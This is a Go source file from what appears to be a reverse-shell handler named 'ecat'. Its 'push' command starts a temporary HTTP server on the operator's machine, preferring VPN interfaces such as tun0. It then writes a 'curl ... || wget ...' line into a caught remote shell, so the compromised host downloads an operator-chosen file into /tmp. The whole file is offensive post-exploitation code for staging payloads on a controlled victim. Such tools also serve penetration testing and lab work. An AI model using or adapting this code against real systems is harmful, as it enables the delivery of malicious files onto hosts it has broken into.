package push

import (
	"fmt"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"time"

	"ecat/internal/args"
	"ecat/internal/conn"
	"ecat/internal/log"
)

func LocalIP() string {
	ifs, _ := net.Interfaces()
	prefer := map[string]bool{"tun0": true, "tap0": true, "wg0": true}
	var fallback string
	for _, ifc := range ifs {
		if ifc.Flags&net.FlagUp == 0 || ifc.Flags&net.FlagLoopback != 0 {
			continue
		}
		addrs, _ := ifc.Addrs()
		for _, a := range addrs {
			var ip net.IP
			switch v := a.(type) {
			case *net.IPNet:
				ip = v.IP
			case *net.IPAddr:
				ip = v.IP
			}
			if ip == nil || ip.To4() == nil {
				continue
			}
			if prefer[ifc.Name] {
				return ip.String()
			}
			if fallback == "" {
				fallback = ip.String()
			}
		}
	}
	return fallback
}

func CmdPush(a []string) {
	if len(a) < 2 {
		log.Warn("usage: push shN <local_file> [remote_path]")
		return
	}
	s := conn.FindShell(args.AtoiSh(a[0]))
	if s == nil {
		log.Warn("no such shell: %s", a[0])
		return
	}
	local := a[1]
	if _, err := os.Stat(local); err != nil {
		log.Errp("push: %v", err)
		return
	}
	name := filepath.Base(local)
	remote := "/tmp/" + name
	if len(a) >= 3 {
		remote = a[2]
	}
	ip := LocalIP()
	if ip == "" {
		log.Errp("push: no local IP found")
		return
	}
	ln, err := net.Listen("tcp", ":0")
	if err != nil {
		log.Errp("push: %v", err)
		return
	}
	port := ln.Addr().(*net.TCPAddr).Port
	srv := &http.Server{Handler: http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		http.ServeFile(w, r, local)
	})}
	go srv.Serve(ln)
	log.Info("push: serving http://%s:%d/%s -> %s (10m)", ip, port, name, remote)
	url := fmt.Sprintf("http://%s:%d/%s", ip, port, name)
	cmd := fmt.Sprintf("curl -s %s -o %s || wget -q %s -O %s\n", url, remote, url, remote)
	s.Mu.Lock()
	s.Conn.Write([]byte(cmd))
	s.Mu.Unlock()

	go func() {
		time.Sleep(10 * time.Minute)
		srv.Close()
	}()
}